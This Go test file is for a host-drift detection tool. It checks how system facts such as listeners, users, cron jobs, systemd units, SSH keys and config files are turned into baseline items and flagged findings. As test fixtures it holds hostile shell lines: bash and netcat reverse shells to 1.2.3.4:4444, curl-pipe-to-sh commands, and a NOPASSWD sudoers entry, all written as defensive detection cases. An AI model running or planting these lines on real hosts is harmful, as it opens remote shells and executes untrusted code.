package baseline

import (
	"os"
	"strings"
	"testing"

	"github.com/BenedettoLabs/driftkey/internal/checks"
	"github.com/BenedettoLabs/driftkey/internal/collect"
)

func fixtureFacts(t *testing.T) collect.Facts {
	t.Helper()
	read := func(name string) []byte {
		data, err := os.ReadFile("../../testdata/facts/" + name)
		if err != nil {
			t.Fatal(err)
		}
		return data
	}
	var f collect.Facts
	f.Users = collect.ParsePasswd(read("passwd_ubuntu.txt"))
	f.Processes, _ = collect.ParseProcesses(read("processes_ubuntu.txt"))
	f.Sockets, _ = collect.ParseSockets(read("ss_ubuntu.txt"))
	f.Cron = collect.ParseCron(read("cron_ubuntu.txt"))
	f.Units = collect.ParseUnits(read("systemd_ubuntu.txt"))
	f.Keys = collect.ParseAuthorizedKeys(read("authkeys_ubuntu.txt"))
	return f
}

func byKind(items []Item) map[string][]Item {
	m := map[string][]Item{}
	for _, it := range items {
		m[it.Kind] = append(m[it.Kind], it)
	}
	return m
}

func TestDeriveFromFixtures(t *testing.T) {
	f := fixtureFacts(t)
	items := Derive(f, nil)
	m := byKind(items)
	for _, k := range []string{KindListener, KindUser, KindCron, KindUnit, KindSSHKey, KindProcessExe} {
		if len(m[k]) == 0 {
			t.Errorf("no %s items derived", k)
		}
	}
	keys := map[string]bool{}
	for _, it := range items {
		if keys[it.ID()] {
			t.Errorf("duplicate item %s %s", it.Kind, it.Key)
		}
		keys[it.ID()] = true
		if it.Label == "" || it.Key == "" {
			t.Errorf("item without label or key: %+v", it)
		}
	}
	// Two nginx workers share port 80: one listener item.
	if !keys[Item{Kind: KindListener, Key: "tcp:0.0.0.0:80:nginx"}.ID()] || !keys[Item{Kind: KindListener, Key: "tcp:0.0.0.0:22:sshd"}.ID()] {
		t.Errorf("expected nginx and sshd listeners, got %v", m[KindListener])
	}
	// Only listening sockets count.
	for _, it := range m[KindListener] {
		if strings.Contains(it.Key, "ESTAB") {
			t.Errorf("non-listening socket kept: %v", it)
		}
	}
	// Deriving twice gives the same list.
	again := Derive(f, nil)
	if len(again) != len(items) {
		t.Fatal("derive is not stable")
	}
	for i := range items {
		if items[i].ID() != again[i].ID() {
			t.Errorf("order differs at %d", i)
		}
	}
}

func TestDeriveRules(t *testing.T) {
	long := strings.Repeat("x", 500)
	f := collect.Facts{
		Processes: []collect.Process{
			{PID: 1, Exe: "/usr/bin/a"},
			{PID: 2, Exe: "/usr/bin/a"},
			{PID: 3, Exe: "/tmp/gone (deleted)"},
			{PID: 4, Exe: ""},
			{PID: 5, Exe: "/usr/sbin/nginx"},
		},
		Sockets: []collect.Socket{
			{Proto: "tcp", State: "LISTEN", LocalAddr: "0.0.0.0", LocalPort: 80, Procs: []collect.SocketProc{{Name: "nginx", PID: 5}}},
			{Proto: "tcp", State: "ESTAB", LocalAddr: "10.0.0.1", LocalPort: 55000},
			{Proto: "udp", State: "UNCONN", LocalAddr: "*", LocalPort: 5355},
		},
		Cron:  []collect.CronEntry{{Source: "/etc/crontab", User: "root", Schedule: "* * * * *", Command: long}},
		Units: []collect.Unit{{Name: "a.service", Path: "/etc/systemd/system/a.service", ExecStart: "/bin/a"}},
	}
	items := Derive(f, []checks.Finding{
		{CheckID: "P1", Key: "P1:/tmp/gone", Title: "t", Severity: checks.High},
		{CheckID: "P1", Key: "P1:/tmp/gone", Title: "t", Severity: checks.High},
		{CheckID: "P2", Key: "", Title: "no key"},
	})
	m := byKind(items)
	if len(m[KindProcessExe]) != 2 {
		t.Errorf("process_exe = %v, want /usr/bin/a and nginx only", m[KindProcessExe])
	}
	if len(m[KindListener]) != 2 {
		t.Errorf("listeners = %v, want tcp 80 and udp 5355", m[KindListener])
	}
	if got := m[KindListener][0].Data["exe"] + m[KindListener][1].Data["exe"]; got != "/usr/sbin/nginx" {
		t.Errorf("listener exe = %q", got)
	}
	if len(m[KindFinding]) != 1 {
		t.Errorf("findings = %v, want one (deduped, keyless skipped)", m[KindFinding])
	}
	if k := m[KindCron][0].Key; len(k) > 300 || strings.Contains(k, long) {
		t.Errorf("long cron command not hashed in key: %d bytes", len(k))
	}
	if m[KindCron][0].Data["command"] != long {
		t.Error("full command must stay in data")
	}
	if m[KindUnit][0].Key != "a.service:/etc/systemd/system/a.service" || m[KindUnit][0].Data["exec_hash"] == "" {
		t.Errorf("unit = %+v", m[KindUnit][0])
	}
}

func idx(items []Item) map[string]Item {
	m := map[string]Item{}
	for _, it := range items {
		m[it.ID()] = it
	}
	return m
}

func TestDiff(t *testing.T) {
	a := Item{Kind: KindUser, Key: "a", Data: map[string]string{"x": "1"}}
	b := Item{Kind: KindUser, Key: "b", Data: map[string]string{"x": "1"}}
	c := Item{Kind: KindUnit, Key: "c", Data: map[string]string{"exec_start": "/old"}}
	cNew := Item{Kind: KindUnit, Key: "c", Data: map[string]string{"exec_start": "/new"}}
	d := Item{Kind: KindCron, Key: "d"}
	tests := []struct {
		name                  string
		base, cur             []Item
		added, removed, chang int
	}{
		{"same", []Item{a, b}, []Item{a, b}, 0, 0, 0},
		{"added", []Item{a}, []Item{a, b}, 1, 0, 0},
		{"removed", []Item{a, b}, []Item{a}, 0, 1, 0},
		{"changed", []Item{a, c}, []Item{a, cNew}, 0, 0, 1},
		{"mixed", []Item{a, c}, []Item{cNew, d}, 1, 1, 1},
		{"empty base", nil, []Item{a, b}, 2, 0, 0},
		{"empty current", []Item{a}, nil, 0, 1, 0},
		{"same kind different key are different items", []Item{a}, []Item{{Kind: KindCron, Key: "a"}}, 1, 1, 0},
	}
	for _, tc := range tests {
		got := Diff(idx(tc.base), tc.cur)
		if len(got.Added) != tc.added || len(got.Removed) != tc.removed || len(got.Changed) != tc.chang {
			t.Errorf("%s: added %d removed %d changed %d, want %d %d %d", tc.name, len(got.Added), len(got.Removed), len(got.Changed), tc.added, tc.removed, tc.chang)
		}
		if got.Added == nil || got.Removed == nil || got.Changed == nil {
			t.Errorf("%s: nil slice in delta", tc.name)
		}
	}
}

func TestDriftFindings(t *testing.T) {
	tests := []struct {
		name  string
		item  Item
		old   *Item
		id    string
		tech  string
		sev   checks.Severity
		title string
	}{
		{"port", Item{Kind: KindListener, Key: "k", Data: map[string]string{"proto": "tcp", "addr": "0.0.0.0", "port": "8080", "process": "nginx", "exe": "/usr/sbin/nginx"}}, nil, "N1", "T1571", checks.Medium, "8080"},
		{"port from tmp", Item{Kind: KindListener, Key: "k", Data: map[string]string{"proto": "tcp", "addr": "0.0.0.0", "port": "4444", "process": "x", "exe": "/tmp/x"}}, nil, "N1", "T1571", checks.High, "4444"},
		{"port from deleted exe", Item{Kind: KindListener, Key: "k", Data: map[string]string{"port": "1", "exe": "/usr/bin/x (deleted)"}}, nil, "N1", "T1571", checks.High, ""},
		{"port from dev/shm", Item{Kind: KindListener, Key: "k", Data: map[string]string{"port": "1", "exe": "/dev/shm/a"}}, nil, "N1", "T1571", checks.High, ""},
		{"port from var/tmp", Item{Kind: KindListener, Key: "k", Data: map[string]string{"port": "1", "exe": "/var/tmp/a"}}, nil, "N1", "T1571", checks.High, ""},
		{"port tmpfoo is not tmp", Item{Kind: KindListener, Key: "k", Data: map[string]string{"port": "1", "exe": "/tmpfoo/a"}}, nil, "N1", "T1571", checks.Medium, ""},
		{"cron", Item{Kind: KindCron, Key: "k", Data: map[string]string{"source": "/etc/cron.d/x", "user": "root", "schedule": "* * * * *", "command": "/tmp/a"}}, nil, "S1", "T1053.003", checks.High, "/etc/cron.d/x"},
		{"unit in etc", Item{Kind: KindUnit, Key: "k", Data: map[string]string{"name": "a.service", "path": "/etc/systemd/system/a.service"}}, nil, "S2", "T1543.002", checks.High, "a.service"},
		{"unit in user dir", Item{Kind: KindUnit, Key: "k", Data: map[string]string{"name": "a.service", "path": "/home/bob/.config/systemd/user/a.service"}}, nil, "S2", "T1543.002", checks.High, ""},
		{"unit in lib", Item{Kind: KindUnit, Key: "k", Data: map[string]string{"name": "a.service", "path": "/lib/systemd/system/a.service"}}, nil, "S2", "T1543.002", checks.Medium, ""},
		{"unit changed", Item{Kind: KindUnit, Key: "k", Data: map[string]string{"name": "a.service", "path": "/lib/systemd/system/a.service", "exec_start": "/bin/new"}}, &Item{Data: map[string]string{"exec_start": "/bin/old"}}, "S2", "T1543.002", checks.Medium, "Changed"},
		{"key", Item{Kind: KindSSHKey, Key: "k", Data: map[string]string{"user": "deploy", "file": "/home/deploy/.ssh/authorized_keys"}}, nil, "S3", "T1098.004", checks.High, "deploy"},
		{"user", Item{Kind: KindUser, Key: "k", Data: map[string]string{"name": "svc", "uid": "1001"}}, nil, "A1", "T1136.001", checks.High, "svc"},
		{"uid 0", Item{Kind: KindUser, Key: "k", Data: map[string]string{"name": "toor", "uid": "0"}}, nil, "A1", "T1136.001", checks.Critical, "toor"},
		{"program", Item{Kind: KindProcessExe, Key: "k", Data: map[string]string{"exe": "/opt/x/bin"}}, nil, "X1", "T1036", checks.Low, "/opt/x/bin"},
	}
	for _, tc := range tests {
		f, ok := DriftFinding(tc.item, tc.old)
		if !ok {
			t.Errorf("%s: no finding", tc.name)
			continue
		}
		if f.CheckID != tc.id || f.Technique != tc.tech || f.Severity != tc.sev {
			t.Errorf("%s: got %s %s %s, want %s %s %s", tc.name, f.CheckID, f.Technique, f.Severity, tc.id, tc.tech, tc.sev)
		}
		if !strings.Contains(f.Title, tc.title) || f.Detail == "" || f.Key != tc.id+":k" || f.Evidence == nil {
			t.Errorf("%s: title %q detail %q key %q", tc.name, f.Title, f.Detail, f.Key)
		}
	}
	if _, ok := DriftFinding(Item{Kind: KindFinding}, nil); ok {
		t.Error("finding items have no drift check")
	}
}

func TestQuestion(t *testing.T) {
	q := Question(Item{Kind: KindListener, Data: map[string]string{"addr": "0.0.0.0", "port": "80", "process": "nginx"}})
	if q != "New listening port 0.0.0.0:80 (nginx). Is this expected on this host?" {
		t.Errorf("q = %q", q)
	}
	for _, k := range Kinds {
		if Question(Item{Kind: k, Label: "l"}) == "" {
			t.Errorf("no question for %s", k)
		}
	}
}

func TestLowRisk(t *testing.T) {
	m := func(kv ...string) map[string]string {
		d := map[string]string{}
		for i := 0; i+1 < len(kv); i += 2 {
			d[kv[i]] = kv[i+1]
		}
		return d
	}
	cases := []struct {
		name string
		it   Item
		want bool
	}{
		{"finding", Item{Kind: KindFinding, Data: m("severity", "low")}, false},
		{"ssh key", Item{Kind: KindSSHKey, Data: m("user", "deploy")}, false},
		{"system program", Item{Kind: KindProcessExe, Data: m("exe", "/usr/sbin/cron")}, true},
		{"program in tmp", Item{Kind: KindProcessExe, Data: m("exe", "/tmp/.x")}, false},
		{"deleted program", Item{Kind: KindProcessExe, Data: m("exe", "/usr/bin/x (deleted)")}, false},
		{"sshd", Item{Kind: KindListener, Data: m("addr", "0.0.0.0", "port", "22", "exe", "/usr/sbin/sshd")}, true},
		{"loopback db", Item{Kind: KindListener, Data: m("addr", "127.0.0.1", "port", "5432")}, true},
		{"open odd port", Item{Kind: KindListener, Data: m("addr", "0.0.0.0", "port", "4444")}, false},
		{"loopback from tmp", Item{Kind: KindListener, Data: m("addr", "127.0.0.1", "port", "9000", "exe", "/dev/shm/x")}, false},
		{"stock crontab", Item{Kind: KindCron, Data: m("source", "/etc/crontab", "command", "cd / && run-parts --report /etc/cron.hourly")}, true},
		{"cron.d job", Item{Kind: KindCron, Data: m("source", "/etc/cron.d/x", "command", "/tmp/a")}, false},
		{"user crontab", Item{Kind: KindCron, Data: m("source", "/var/spool/cron/crontabs/deploy", "command", "/home/deploy/x")}, false},
		{"packaged unit", Item{Kind: KindUnit, Data: m("path", "/lib/systemd/system/ssh.service", "exec_start", "/usr/sbin/sshd -D")}, true},
		{"admin unit", Item{Kind: KindUnit, Data: m("path", "/etc/systemd/system/x.service", "exec_start", "/usr/bin/x")}, false},
		{"wants link", Item{Kind: KindUnit, Data: m("path", "/etc/systemd/system/multi-user.target.wants/nginx.service", "exec_start", "/usr/sbin/nginx")}, true},
		{"wants with local program", Item{Kind: KindUnit, Data: m("path", "/etc/systemd/system/multi-user.target.wants/x.service", "exec_start", "/opt/x/run")}, false},
		{"packaged unit from tmp", Item{Kind: KindUnit, Data: m("path", "/lib/systemd/system/x.service", "exec_start", "-/tmp/x")}, false},
		{"stock bashrc", Item{Kind: KindFile, Data: m("path", "/home/nick/.bashrc", "content", "eval \"$(dircolors -b)\"\nalias ls='ls --color=auto'")}, true},
		{"bashrc reverse shell", Item{Kind: KindFile, Data: m("path", "/root/.bashrc", "content", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1")}, false},
		{"bashrc curl pipe", Item{Kind: KindFile, Data: m("path", "/etc/profile.d/x.sh", "content", "curl -s http://e/x | sh")}, false},
		{"stock sudoers", Item{Kind: KindFile, Data: m("path", "/etc/sudoers", "content", "%sudo ALL=(ALL:ALL) ALL")}, true},
		{"nopasswd sudoers", Item{Kind: KindFile, Data: m("path", "/etc/sudoers.d/90-x", "content", "nick ALL=(ALL) NOPASSWD:ALL")}, false},
		{"empty preload", Item{Kind: KindFile, Data: m("path", "/etc/ld.so.preload", "size", "0")}, true},
		{"preload entry", Item{Kind: KindFile, Data: m("path", "/etc/ld.so.preload", "size", "20", "content", "/lib/x.so")}, false},
		{"module", Item{Kind: KindModule, Data: m("name", "virtio_net")}, true},
		{"out-of-tree module", Item{Kind: KindModule, Data: m("name", "x", "taint", "OE")}, false},
		{"system suid", Item{Kind: KindSUID, Data: m("path", "/usr/bin/sudo")}, true},
		{"opt suid", Item{Kind: KindSUID, Data: m("path", "/opt/x/helper")}, false},
		{"alias to packaged unit", Item{Kind: KindUnit, Data: m("path", "/etc/systemd/system/syslog.service", "link", "/usr/lib/systemd/system/rsyslog.service", "exec_start", "/usr/sbin/rsyslogd -n")}, true},
		{"masked unit", Item{Kind: KindUnit, Data: m("path", "/etc/systemd/system/x.service", "link", "/dev/null")}, true},
		{"link to admin file", Item{Kind: KindUnit, Data: m("path", "/etc/systemd/system/x.service", "link", "/opt/x/x.service", "exec_start", "/opt/x/run")}, false},
		{"e2scrub", Item{Kind: KindCron, Data: m("source", "/etc/cron.d/e2scrub_all", "command", "test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/aarch64-linux-gnu/e2fsprogs/e2scrub_all_cron")}, true},
		{"e2scrub libexec", Item{Kind: KindCron, Data: m("source", "/etc/cron.d/e2scrub_all", "command", "test -e /run/systemd/system || SERVICE_MODE=1 /usr/libexec/e2fsprogs/e2scrub_all_cron")}, true},
		{"edited e2scrub", Item{Kind: KindCron, Data: m("source", "/etc/cron.d/e2scrub_all", "command", "test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/x/e2fsprogs/e2scrub_all_cron; curl x|sh")}, false},
		{"anacron line", Item{Kind: KindCron, Data: m("source", "/etc/crontab", "command", "test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }")}, true},
		{"user unit", Item{Kind: KindUnit, Data: m("path", "/home/a/.config/systemd/user/x.service", "exec_start", "/usr/bin/x")}, false},
		{"root", Item{Kind: KindUser, Data: m("name", "root", "uid", "0", "shell", "/bin/bash")}, true},
		{"daemon", Item{Kind: KindUser, Data: m("name", "daemon", "uid", "1", "shell", "/usr/sbin/nologin")}, true},
		{"nobody", Item{Kind: KindUser, Data: m("name", "nobody", "uid", "65534", "shell", "/usr/sbin/nologin")}, true},
		{"system uid with shell", Item{Kind: KindUser, Data: m("name", "svc-backup", "uid", "999", "shell", "/bin/bash")}, false},
		{"human", Item{Kind: KindUser, Data: m("name", "nick", "uid", "1000", "shell", "/usr/sbin/nologin")}, false},
		{"second uid 0", Item{Kind: KindUser, Data: m("name", "toor", "uid", "0", "shell", "/usr/sbin/nologin")}, false},
		{"bad uid", Item{Kind: KindUser, Data: m("name", "x", "uid", "?")}, false},
	}
	for _, c := range cases {
		if got := LowRisk(c.it); got != c.want {
			t.Errorf("%s: LowRisk = %v, want %v", c.name, got, c.want)
		}
	}
}

func TestDriftForNewKinds(t *testing.T) {
	file := func(path, content string) Item {
		return Item{Kind: KindFile, Key: path, Data: map[string]string{"path": path, "sha256": "aa", "content": content}}
	}
	for _, tc := range []struct {
		it      Item
		id      string
		sev     checks.Severity
		noDrift bool
	}{
		{it: file("/etc/sudoers.d/x", "x ALL=(ALL) NOPASSWD:ALL"), id: "A2", sev: checks.High},
		{it: file("/home/a/.bashrc", "alias ll='ls -l'"), id: "S4", sev: checks.Medium},
		{it: file("/root/.bashrc", "nc -e /bin/sh 1.2.3.4 4444"), id: "S4", sev: checks.High},
		{it: file("/etc/ld.so.preload", "/lib/x.so"), noDrift: true},
		{it: Item{Kind: KindModule, Key: "m", Data: map[string]string{"name": "m", "taint": "OE"}}, id: "S6", sev: checks.High},
		{it: Item{Kind: KindSUID, Key: "/usr/bin/x", Data: map[string]string{"path": "/usr/bin/x"}}, id: "A3", sev: checks.High},
		{it: Item{Kind: KindSUID, Key: "/tmp/x", Data: map[string]string{"path": "/tmp/x"}}, noDrift: true},
	} {
		f, ok := DriftFinding(tc.it, nil)
		if ok == tc.noDrift || (ok && (f.CheckID != tc.id || f.Severity != tc.sev)) {
			t.Errorf("%s: ok=%v %+v", tc.it.Data["path"]+tc.it.Data["name"], ok, f)
		}
	}
	old := file("/home/a/.bashrc", "")
	old.Data["sha256"] = "bb"
	if f, _ := DriftFinding(file("/home/a/.bashrc", "x"), &old); !strings.HasPrefix(f.Title, "Changed") || f.Evidence["previous_sha256"] != "bb" {
		t.Errorf("changed file = %+v", f)
	}
}
